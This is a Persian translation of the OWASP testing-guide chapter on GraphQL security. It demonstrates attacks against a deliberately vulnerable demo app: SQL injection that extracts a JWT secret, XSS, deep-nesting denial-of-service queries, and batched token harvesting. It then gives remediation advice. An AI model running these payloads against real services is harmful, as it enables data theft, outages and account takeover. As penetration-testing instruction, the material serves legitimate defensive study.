# آزمایش GraphQL

*Testing GraphQL*

|شناسه|
|---|
|WSTG-APIT-01|

## خلاصه

GraphQL در APIهای مدرن بسیار محبوب شده است. این فناوری با سادگی و پشتیبانی از اشیای تو در تو، روند توسعه را سریع‌تر می‌کند؛ اما مانند هر فناوری دیگری، می‌تواند برنامه را در معرض سطوح حملهٔ جدید قرار دهد. هدف این بخش، معرفی پیکربندی‌های اشتباه رایج و بردارهای حمله در برنامه‌های مبتنی بر GraphQL است. برخی از این بردارها مختص GraphQL هستند (مثل [پرس‌وجوهای درون‌نگری](#%D9%BE%D8%B1%D8%B3%E2%80%8C%D9%88%D8%AC%D9%88%D9%87%D8%A7%DB%8C-%D8%AF%D8%B1%D9%88%D9%86%E2%80%8C%D9%86%DA%AF%D8%B1%DB%8C)) و برخی دیگر در میان همهٔ APIها مشترک‌اند (مثل [تزریق SQL](#تزریق-sql)).

مثال‌های این بخش بر اساس یک برنامهٔ GraphQL آسیب‌پذیر به نام [poc-graphql](https://github.com/righettod/poc-graphql) طراحی شده‌اند که در یک کانتینر داکر اجرا می‌شود و `localhost:8080/GraphQL` را به‌عنوان نود آسیب‌پذیر GraphQL در دسترس قرار می‌دهد.

## اهداف آزمایش

- اطمینان از استقرار پیکربندی امن و آماده برای محیط تولید.
- اعتبارسنجی همهٔ فیلدهای ورودی در برابر حملات عمومی.
- اطمینان از اعمال کنترل‌های دسترسی مناسب.

## روش انجام آزمایش

آزمایش نودهای GraphQL تفاوت چندانی با آزمایش سایر فناوری‌های API ندارد. مراحل زیر را دنبال کنید:

### پرس‌وجوهای درون‌نگری

با پرس‌وجوهای درون‌نگری (Introspection) در GraphQL می‌توانید بفهمید چه پرس‌وجوهایی پشتیبانی می‌شوند، چه انواع داده‌ای در دسترس است، و به بسیاری از جزئیات دیگری دست یابید که هنگام آزمایش یک سرویس GraphQL به آن‌ها نیاز خواهید داشت.

در [وب‌سایت GraphQL](https://graphql.org/learn/introspection/) درون‌نگری این‌طور تعریف شده است:

> «اغلب مفید است که از یک اسکیمای GraphQL بپرسیم چه پرس‌وجوهایی را پشتیبانی می‌کند. GraphQL این کار را از طریق سیستم درون‌نگری ممکن می‌کند!»

برای استخراج این اطلاعات و نمایش گرافیکی خروجی، دو روش زیر وجود دارد:

#### استفاده از درون‌نگری بومی GraphQL

ساده‌ترین راه، ارسال یک درخواست HTTP (با یک پروکسی واسط) همراه با Payload زیر است که از مقاله‌ای در [Medium](https://medium.com/@the.bilal.rizwan/graphql-common-vulnerabilities-how-to-exploit-them-464f9fdce696) گرفته شده است:

```graphql
query IntrospectionQuery {
  __schema {
    queryType {
      name
    }
    mutationType {
      name
    }
    subscriptionType {
      name
    }
    types {
      ...FullType
    }
    directives {
      name
      description
      locations
      args {
        ...InputValue
      }
    }
  }
}
fragment FullType on __Type {
  kind
  name
  description
  fields(includeDeprecated: true) {
    name
    description
    args {
      ...InputValue
    }
    type {
      ...TypeRef
    }
    isDeprecated
    deprecationReason
  }
  inputFields {
    ...InputValue
  }
  interfaces {
    ...TypeRef
  }
  enumValues(includeDeprecated: true) {
    name
    description
    isDeprecated
    deprecationReason
  }
  possibleTypes {
    ...TypeRef
  }
}
fragment InputValue on __InputValue {
  name
  description
  type {
    ...TypeRef
  }
  defaultValue
}
fragment TypeRef on __Type {
  kind
  name
  ofType {
    kind
    name
    ofType {
      kind
      name
      ofType {
        kind
        name
        ofType {
          kind
          name
          ofType {
            kind
            name
            ofType {
              kind
              name
              ofType {
                kind
                name
              }
            }
          }
        }
      }
    }
  }
}
```

نتیجه معمولاً بسیار طولانی است (به همین دلیل اینجا خلاصه شده) و شامل کل اسکیمای سرویس GraphQL خواهد بود.

پاسخ:

```json
{
  "data": {
    "__schema": {
      "queryType": {
        "name": "Query"
      },
      "mutationType": {
        "name": "Mutation"
      },
      "subscriptionType": {
        "name": "Subscription"
      },
      "types": [
        {
          "kind": "ENUM",
          "name": "__TypeKind",
          "description": "An enum describing what kind of type a given __Type is",
          "fields": null,
          "inputFields": null,
          "interfaces": null,
          "enumValues": [
            {
              "name": "SCALAR",
              "description": "Indicates this type is a scalar.",
              "isDeprecated": false,
              "deprecationReason": null
            },
            {
              "name": "OBJECT",
              "description": "Indicates this type is an object. `fields` and `interfaces` are valid fields.",
              "isDeprecated": false,
              "deprecationReason": null
            },
            {
              "name": "INTERFACE",
              "description": "Indicates this type is an interface. `fields` and `possibleTypes` are valid fields.",
              "isDeprecated": false,
              "deprecationReason": null
            },
            {
              "name": "UNION",
              "description": "Indicates this type is a union. `possibleTypes` is a valid field.",
              "isDeprecated": false,
              "deprecationReason": null
            },
          ],
          "possibleTypes": null
        }
      ]
    }
  }
}
```

برای درک بهتر نقطهٔ پایانی GraphQL می‌توانید از ابزاری مثل [GraphQL Voyager](https://apis.guru/graphql-voyager/) استفاده کنید:

![GraphQL Voyager](images/Voyager.png)\
*شکل 12.1-1: GraphQL Voyager*

این ابزار یک نمودار موجودیت-رابطه (ERD) از اسکیمای GraphQL می‌سازد و دید بهتری نسبت به اجزای مختلف سیستمی که آزمایش می‌کنید به شما می‌دهد. با بررسی این نمودار می‌فهمید که مثلاً می‌توانید جدول Dog را پرس‌وجو کنید و یک Dog چه ویژگی‌هایی دارد:

- ID
- name
- veterinary (ID)

این روش یک محدودیت دارد: GraphQL Voyager تمام کارهایی را که می‌توان با GraphQL انجام داد نمایش نمی‌دهد. برای مثال، جهش‌های (Mutation) در دسترس در نمودار بالا دیده نمی‌شوند. راهکار بهتر این است که هم از Voyager و هم از یکی از روش‌های زیر استفاده کنید.

#### استفاده از GraphiQL

[GraphiQL](https://github.com/graphql/graphiql) یک IDE مبتنی بر وب و بخشی از پروژهٔ GraphQL است که عمدتاً برای توسعه و دیباگ به کار می‌رود. توصیهٔ امنیتی این است که در محیط تولید اجازهٔ دسترسی کاربران به آن داده نشود. با این حال، اگر محیط استیجینگ را آزمایش می‌کنید، ممکن است به آن دسترسی داشته باشید و در کار با پرس‌وجوهای درون‌نگری در زمان صرفه‌جویی کنید (البته درون رابط GraphiQL هم می‌توانید از درون‌نگری استفاده کنید).

GraphiQL یک بخش مستندات دارد که با استفاده از داده‌های اسکیما، مستندی از سرویس فعال GraphQL می‌سازد. این مستند شامل انواع داده، جهش‌ها و تقریباً تمام اطلاعاتی است که از طریق درون‌نگری قابل استخراج است.

#### استفاده از GraphQL Playground

[GraphQL Playground](https://github.com/graphql/graphql-playground) یک کلاینت GraphQL است که می‌توانید با آن پرس‌وجوهای مختلف را آزمایش کنید، IDEهای GraphQL را به محیط‌های مجزا (Playground) تقسیم کنید و آن‌ها را بر اساس موضوع یا نام دسته‌بندی کنید. درست مثل GraphiQL، این ابزار هم بدون نیاز به ارسال دستی پرس‌وجوهای درون‌نگری و پردازش پاسخ‌ها، مستندات API را می‌سازد. مزیت مهم دیگر آن این است که نیازی به فعال بودن رابط GraphiQL ندارد؛ می‌توانید آن را مستقیماً به URL نود GraphQL متصل کنید یا به‌صورت محلی با یک فایل داده به کار ببرید. همچنین می‌توان از GraphQL Playground مستقیماً برای آزمایش آسیب‌پذیری‌ها استفاده کرد، بنابراین برای ارسال درخواست‌های HTTP ساده به پروکسی واسط نیاز ندارید. این ابزار برای تعامل و ارزیابی مقدماتی مناسب است؛ اما برای Payloadهای پیشرفته‌تر بهتر است از پروکسی واسط استفاده کنید.

توجه داشته باشید که در برخی موارد، باید هدرهای HTTP را در پایین رابط تنظیم کنید تا شناسهٔ نشست یا سایر سازوکارهای احراز هویت ارسال شوند. این قابلیت به شما اجازه می‌دهد چند «IDE» با سطوح دسترسی متفاوت بسازید و وجود مشکلات مجوزدهی را بررسی کنید.

![مستندات سطح بالای API در GraphQL Playground](images/Playground1.png)\
*شکل 12.1-2: مستندات سطح بالای API در GraphQL Playground*

![اسکیمای API در GraphQL Playground](images/Playground2.png)\
*شکل 12.1-3: اسکیمای API در GraphQL Playground*

حتی می‌توانید اسکیماها را دانلود کنید تا در Voyager استفاده کنید.

#### نتیجه‌گیری درون‌نگری

درون‌نگری قابلیت مفیدی است که اطلاعات کاملی از سرویس GraphQL در اختیار کاربران می‌گذارد؛ اما در عین حال همین اطلاعات را در دسترس مهاجمان هم قرار می‌دهد. بهترین راهکار، محدود کردن دسترسی به پرس‌وجوهای درون‌نگری است، زیرا غیرفعال کردن کامل آن ممکن است عملکرد برخی ابزارها یا درخواست‌ها را مختل کند. از آن‌جا که GraphQL معمولاً رابطی به APIهای بک‌اند سیستم است، باید کنترل دسترسی سخت‌گیرانه‌ای روی آن اعمال شود.

### مجوزدهی

درون‌نگری نخستین نقطه‌ای است که باید در آن به دنبال مشکلات مجوزدهی بگردید. همان‌طور که اشاره شد، دسترسی به این قابلیت باید محدود شود، چون امکان استخراج و جمع‌آوری اطلاعات را فراهم می‌کند. پس از آن‌که به اسکیما دست یافتید و دانستید چه اطلاعات حساسی برای استخراج وجود دارد، باید پرس‌وجوهایی ارسال کنید تا بررسی شود آیا به‌دلیل نبود سطح دسترسی کافی مسدود می‌شوند یا نه. GraphQL به‌صورت پیش‌فرض مجوزدهی را اعمال نمی‌کند، بنابراین مسئولیت کنترل دسترسی بر عهدهٔ خود برنامه است.

در مثال‌های قبلی، خروجی پرس‌وجوی درون‌نگری نشان می‌دهد پرس‌وجویی به نام `auth` وجود دارد. این به نظر می‌رسد جای خوبی برای استخراج اطلاعات حساسی مثل توکن‌های API، رمزهای عبور و غیره باشد.

![پرس‌وجوی احراز هویت GraphQL](images/auth1.png)\
*شکل 12.1-4: API پرس‌وجوی احراز هویت GraphQL*

آزمایش پیاده‌سازی مجوزدهی از یک سرویس به سرویس دیگر متفاوت است، زیرا هر اسکیما اطلاعات حساس متفاوتی دارد و در نتیجه اهداف آزمایش هم فرق می‌کند.

در این مثال آسیب‌پذیر، هر کاربری (حتی بدون احراز هویت) می‌تواند به توکن‌های احراز هویت همهٔ دامپزشکان ثبت‌شده در پایگاه داده دسترسی پیدا کند. از این توکن‌ها می‌توان برای انجام سایر عملیات مجاز در اسکیما استفاده کرد؛ مثلاً مرتبط کردن یا جدا کردن یک سگ از هر دامپزشک از طریق جهش‌ها، حتی اگر توکن ارسال‌شده در درخواست متعلق به آن دامپزشک نباشد.

در مثال زیر، آزمایش‌کننده با یک توکن استخراج‌شده که متعلق به خودش نیست، به‌عنوان دامپزشک «Benoit» عملیاتی انجام می‌دهد:

```graphql
query brokenAccessControl {
  myInfo(accessToken:"eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJhdWQiOiJwb2MiLCJzdWIiOiJKdWxpZW4iLCJpc3MiOiJBdXRoU3lzdGVtIiwiZXhwIjoxNjAzMjkxMDE2fQ.r3r0hRX_t7YLiZ2c2NronQ0eJp8fSs-sOUpLyK844ew", veterinaryId: 2){
    id, name, dogs {
      name
    }
  }
}
```

و پاسخ:

```json
{
  "data": {
    "myInfo": {
      "id": 2,
      "name": "Benoit",
      "dogs": [
        {
          "name": "Babou"
        },
        {
          "name": "Baboune"
        },
        {
          "name": "Babylon"
        },
        {
          "name": "..."
        }
      ]
    }
  }
}
```

تمام سگ‌های فهرست متعلق به Benoit هستند، نه صاحب توکن احراز هویت. وقتی مجوزدهی به‌درستی پیاده‌سازی نشده باشد، چنین اقداماتی امکان‌پذیر می‌شود.

### تزریق

GraphQL در واقع لایهٔ API برنامه را پیاده‌سازی می‌کند و معمولاً درخواست‌ها را مستقیماً به یک API بک‌اند یا پایگاه داده می‌فرستد. به همین دلیل می‌توانید از آسیب‌پذیری‌های زیربنایی مثل تزریق SQL، تزریق فرمان، اسکریپت‌نویسی بین‌سایتی و موارد مشابه بهره‌برداری کنید؛ استفاده از GraphQL فقط نقطهٔ ورود Payload مخرب را تغییر می‌دهد.

برای گرفتن ایده می‌توانید به سایر سناریوهای راهنمای آزمایش OWASP مراجعه کنید.

GraphQL همچنین دارای اسکالرهایی (Scalar) است که معمولاً برای انواع دادهٔ سفارشیِ فاقد نوع بومی (مثل DateTime) به کار می‌روند. این انواع داده اعتبارسنجی پیش‌فرض ندارند و گزینه‌های خوبی برای آزمایش هستند.

#### تزریق SQL

در برنامهٔ نمونه، پرس‌وجوی `dogs(namePrefix: String, limit: Int = 500): [Dog!]` به‌طور عمدی آسیب‌پذیر طراحی شده است، زیرا پارامتر `namePrefix` مستقیماً به رشتهٔ پرس‌وجوی SQL الحاق می‌شود. الحاق مستقیم ورودی کاربر یک اشتباه رایج در توسعهٔ برنامه‌هاست که آن‌ها را در معرض تزریق SQL قرار می‌دهد.

پرس‌وجوی زیر اطلاعات را از جدول `CONFIG` درون پایگاه داده استخراج می‌کند:

```graphql
query sqli {
  dogs(namePrefix: "ab%' UNION ALL SELECT 50 AS ID, C.CFGVALUE AS NAME, NULL AS VETERINARY_ID FROM CONFIG C LIMIT ? -- ", limit: 1000) {
    id
    name
  }
}
```

پاسخ این پرس‌وجو این است:

```json
{
  "data": {
    "dogs": [
      {
        "id": 1,
        "name": "Abi"
      },
      {
        "id": 2,
        "name": "Abime"
      },
      {
        "id": 3,
        "name": "..."
      },
      {
        "id": 50,
        "name": "$Nf!S?(.}DtV2~:Txw6:?;D!M+Z34^"
      }
    ]
  }
}
```

پاسخ این پرس‌وجو حاوی کلید محرمانه‌ای است که برای امضای JWTها در برنامهٔ نمونه استفاده می‌شود؛ اطلاعاتی که بسیار حساس است.

برای این‌که بدانید در هر برنامه به‌دنبال چه چیزی بگردید، شناخت معماری برنامه و نحوهٔ سازمان‌دهی جدول‌های پایگاه داده بسیار کمک می‌کند. همچنین می‌توانید از ابزارهایی مثل `sqlmap` برای یافتن مسیرهای تزریق و حتی خودکارسازی استخراج داده از پایگاه داده استفاده کنید.

#### اسکریپت‌نویسی بین‌سایتی (XSS)

اسکریپت‌نویسی بین‌سایتی وقتی رخ می‌دهد که مهاجم کد اجرایی‌ای را تزریق کند که بعداً توسط مرورگر اجرا می‌شود. دربارهٔ روش‌های آزمایش XSS می‌توانید در فصل [اعتبارسنجی ورودی](../07-Input_Validation_Testing/README.md) بخوانید. برای بررسی XSS بازتابی می‌توانید از Payloadهای معرفی‌شده در [آزمایش اسکریپت‌نویسی بین‌سایتی بازتابی](../07-Input_Validation_Testing/01-Testing_for_Reflected_Cross_Site_Scripting.md) استفاده کنید.

در این مثال، پیام‌های خطا ممکن است ورودی کاربر را بازتاب دهند و زمینهٔ وقوع XSS را فراهم کنند.

Payload:

```graphql
query xss  {
  myInfo(veterinaryId:"<script>alert('1')</script>" ,accessToken:"<script>alert('1')</script>") {
    id
    name
  }
}
```

پاسخ:

```json
{
  "data": null,
  "errors": [
    {
      "message": "Validation error of type WrongType: argument 'veterinaryId' with value 'StringValue{value='<script>alert('1')</script>'}' is not a valid 'Int' @ 'myInfo'",
      "locations": [
        {
          "line": 2,
          "column": 10,
          "sourceName": null
        }
      ],
      "description": "argument 'veterinaryId' with value 'StringValue{value='<script>alert('1')</script>'}' is not a valid 'Int'",
      "validationErrorType": "WrongType",
      "queryPath": [
        "myInfo"
      ],
      "errorType": "ValidationError",
      "extensions": null,
      "path": null
    }
  ]
}
```

### پرس‌وجوهای انکار سرویس (DoS)

GraphQL رابط بسیار ساده‌ای برای استفاده از پرس‌وجوها و اشیای تو در تو در اختیار توسعه‌دهندگان می‌گذارد. مهاجم می‌تواند از همین قابلیت به‌شکل مخرب استفاده کند و با ارسال یک پرس‌وجوی تو در توی عمیق (شبیه یک تابع بازگشتی)، منابع CPU، حافظه یا سایر منابع محاسباتی را مصرف کرده و باعث انکار سرویس شود.

با نگاهی به _شکل 12.1-1_ می‌بینید که می‌توان حلقه‌ای ساخت که در آن یک شیء Dog شامل یک شیء Veterinary باشد و این تودرتویی تا بی‌نهایت ادامه پیدا کند.

این ساختار امکان اجرای یک پرس‌وجوی عمیق را می‌دهد که می‌تواند برنامه را تحت فشار قرار دهد و از کار بیندازد (overload):

```graphql
query dos {
  allDogs(onlyFree: false, limit: 1000000) {
    id
    name
    veterinary {
      id
      name
      dogs {
        id
        name
        veterinary {
          id
          name
          dogs {
            id
            name
            veterinary {
              id
              name
              dogs {
                id
                name
                veterinary {
                  id
                  name
                  dogs {
                    id
                    name
                    veterinary {
                      id
                      name
                      dogs {
                        id
                        name
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
}
```

چند راهکار امنیتی برای جلوگیری از این نوع پرس‌وجوها وجود دارد که در بخش [اصلاح](#اصلاح) فهرست شده‌اند. پرس‌وجوهای سوءاستفاده‌گر می‌توانند باعث بروز مشکلاتی مانند DoS در سرویس‌های GraphQL شوند و باید حتماً در آزمایش‌ها پوشش داده شوند.

### حملات بچینگ

GraphQL از ارسال دسته‌ای (بچینگ) چند پرس‌وجو در قالب یک درخواست واحد پشتیبانی می‌کند. این قابلیت به کاربران اجازه می‌دهد چند شیء یا چند نمونه از اشیا را به‌صورت بهینه درخواست کنند؛ اما مهاجم می‌تواند از آن برای انجام حملهٔ بچینگ سوءاستفاده کند. ارسال بیش از یک پرس‌وجو در یک درخواست به شکل زیر است:

```graphql
[
  {
    query: < query 0 >,
    variables: < variables for query 0 >,
  },
  {
    query: < query 1 >,
    variables: < variables for query 1 >,
  },
  {
    query: < query n >
    variables: < variables for query n >,
  }
]
```

در برنامهٔ نمونه، می‌توان با ارسال یک درخواست واحد و استفاده از شناسه‌های قابل حدس (اعداد صحیح افزایشی)، نام تمام دامپزشکان را استخراج کرد. مهاجم سپس از این نام‌ها برای گرفتن توکن‌های دسترسی استفاده می‌کند. به‌جای ارسال تعداد زیادی درخواست جداگانه — که ممکن است توسط فایروال برنامه وب یا محدودکنندهٔ نرخ مثل Nginx مسدود شوند — این پرس‌وجوها در یک درخواست بچ می‌شوند. در نتیجه تعداد درخواست‌های شبکه بسیار کم است و امکان انجام حملهٔ جست‌وجوی فراگیر (brute force) به‌شکل کارآمد و بدون شناسایی فراهم می‌شود. مثال زیر این نوع پرس‌وجو را نشان می‌دهد:

```graphql
query {
  Veterinary(id: "1") {
    name
  }
  second:Veterinary(id: "2") {
    name
  }
  third:Veterinary(id: "3") {
    name
  }
}
```

این پرس‌وجو نام دامپزشکان را در اختیار مهاجم می‌گذارد و همان‌طور که پیش‌تر نشان داده شد، می‌توان از این نام‌ها برای ارسال دسته‌ای چند پرس‌وجو و دریافت توکن احراز هویت آن‌ها استفاده کرد. برای مثال:

```graphql
query {
  auth(veterinaryName: "Julien")
  second: auth(veterinaryName:"Benoit")
}
```

حملات بچینگ می‌توانند بسیاری از کنترل‌های امنیتی وب‌سایت‌ها را دور بزنند. همچنین از آن‌ها برای شمارش اشیا و تلاش برای شکستن احراز هویت چندعاملی یا سایر اطلاعات حساس با روش جست‌وجوی فراگیر (brute force) استفاده می‌شود.

### پیام خطای جزئی

GraphQL ممکن است در زمان اجرا با خطاهای غیرمنتظره روبه‌رو شود. در چنین شرایطی، سرور ممکن است پاسخ خطایی برگرداند که جزئیات داخلی خطا، پیکربندی‌ها یا داده‌های برنامه را فاش کند و اطلاعات ارزشمندی در اختیار مهاجم بگذارد. در فرایند آزمایش باید پیام‌های خطا را با ارسال داده‌های غیرمنتظره (فازینگ) بررسی کنید و پاسخ‌ها را برای یافتن هرگونه اطلاعات حساس احتمالی تحلیل کنید.

### افشای API زیربنایی

GraphQL فناوری نسبتاً جدیدی است و برخی برنامه‌ها در حال مهاجرت از APIهای قدیمی به آن هستند. در بسیاری از موارد، GraphQL به‌عنوان یک لایهٔ استاندارد مستقر می‌شود که درخواست‌ها (نوشته‌شده با نحو GraphQL) و پاسخ‌ها را به یک API زیربنایی ترجمه می‌کند. اگر درخواست‌های ارسالی به API زیربنایی از نظر مجوزدهی به‌درستی بررسی نشوند، ممکن است امکان افزایش سطح دسترسی به وجود بیاید.

برای مثال، درخواستی با پارامتر `id=1/delete` ممکن است به‌صورت `/api/users/1/delete` تفسیر شود و این مشکل می‌تواند به دست‌کاری سایر منابع متعلق به `user=1` نیز گسترش یابد. همچنین ممکن است درخواست با سطح دسترسیِ خود نود GraphQL اجرا شود، نه سطح دسترسی کاربر درخواست‌کننده.

بنابراین آزمایش‌کننده باید بررسی کند آیا امکان دسترسی مستقیم به متدهای API زیربنایی و افزایش سطح دسترسی وجود دارد یا نه.

## اصلاح

- دسترسی به پرس‌وجوهای درون‌نگری را محدود کنید.
- اعتبارسنجی ورودی را پیاده‌سازی کنید.
  - GraphQL راهکار بومی برای اعتبارسنجی ورودی ندارد، اما یک پروژهٔ متن‌باز به نام ["graphql-constraint-directive"](https://github.com/confuser/graphql-constraint-directive) وجود دارد که اجازه می‌دهد اعتبارسنجی ورودی در خود تعریف اسکیما انجام شود.
  - اعتبارسنجی ورودی به‌تنهایی مفید است، اما کافی نیست و برای کاهش حملات تزریق باید اقدامات تکمیلی نیز انجام شود.
- برای جلوگیری از پرس‌وجوهای سوءاستفاده‌گر، تدابیر امنیتی پیاده‌سازی کنید:
  - تایم‌اوت‌ها: زمان مجاز برای اجرای هر پرس‌وجو را محدود کنید.
  - حداکثر عمق پرس‌وجو: عمق مجاز پرس‌وجوها را محدود کنید تا از مصرف بی‌رویهٔ منابع توسط پرس‌وجوهای بیش‌ازحد عمیق جلوگیری شود.
  - تعیین حداکثر پیچیدگی پرس‌وجو: پیچیدگی پرس‌وجوها را محدود کنید تا سوءاستفاده از منابع GraphQL کاهش یابد.
  - محدودسازی مبتنی بر زمان سرور: مقدار زمان پردازش سروری را که یک کاربر می‌تواند مصرف کند محدود کنید.
  - محدودسازی مبتنی بر پیچیدگی پرس‌وجو: مجموع پیچیدگی پرس‌وجوهایی را که یک کاربر می‌تواند مصرف کند محدود کنید.
- ارسال پیام‌های خطای عمومی: از پیام‌های خطای کلی استفاده کنید که جزئیات پیاده‌سازی و استقرار را فاش نمی‌کنند.
- کاهش خطر حملات بچینگ:
  - محدودیت نرخ (rate limiting) درخواست اشیا را در کد پیاده‌سازی کنید.
  - امکان بچینگ را برای اشیای حساس غیرفعال کنید.
  - تعداد پرس‌وجوهایی را که می‌توانند هم‌زمان اجرا شوند محدود کنید.

برای اطلاعات بیشتر دربارهٔ اصلاح ضعف‌های GraphQL، به [برگه تقلب GraphQL](https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html) مراجعه کنید.

## ابزارها

- [GraphQL Playground](https://github.com/prisma-labs/graphql-playground)
- [GraphQL Voyager](https://apis.guru/graphql-voyager/)
- [sqlmap](https://github.com/sqlmapproject/sqlmap)
- [InQL (Burp Extension)](https://portswigger.net/bappstore/296e9a0730384be4b2fffef7b4e19b1f)
- [GraphQL Raider (Burp Extension)](https://portswigger.net/bappstore/4841f0d78a554ca381c65b26d48207e6)
- [GraphQL (Add-on for OWASP ZAP)](https://www.zaproxy.org/blog/2020-08-28-introducing-the-graphql-add-on-for-zap/)

## منابع

- [poc-graphql](https://github.com/righettod/poc-graphql)
- [GraphQL Official Site](https://graphql.org/learn/)
- [Howtographql - Security](https://www.howtographql.com/advanced/4-security/)
- [GraphQL Constraint Directive](https://github.com/confuser/graphql-constraint-directive)
- [آزمایش سمت کاربر](../11-Client-side_Testing/README.md) (آسیب‌پذیری‌های XSS و دیگر آسیب‌پذیری‌ها)
- [5 Common GraphQL Security Vulnerabilities](https://carvesystems.com/news/the-5-most-common-graphql-security-vulnerabilities/)
- [GraphQL common vulnerabilities and how to exploit them](https://medium.com/@the.bilal.rizwan/graphql-common-vulnerabilities-how-to-exploit-them-464f9fdce696)
- [GraphQL CS](https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html)
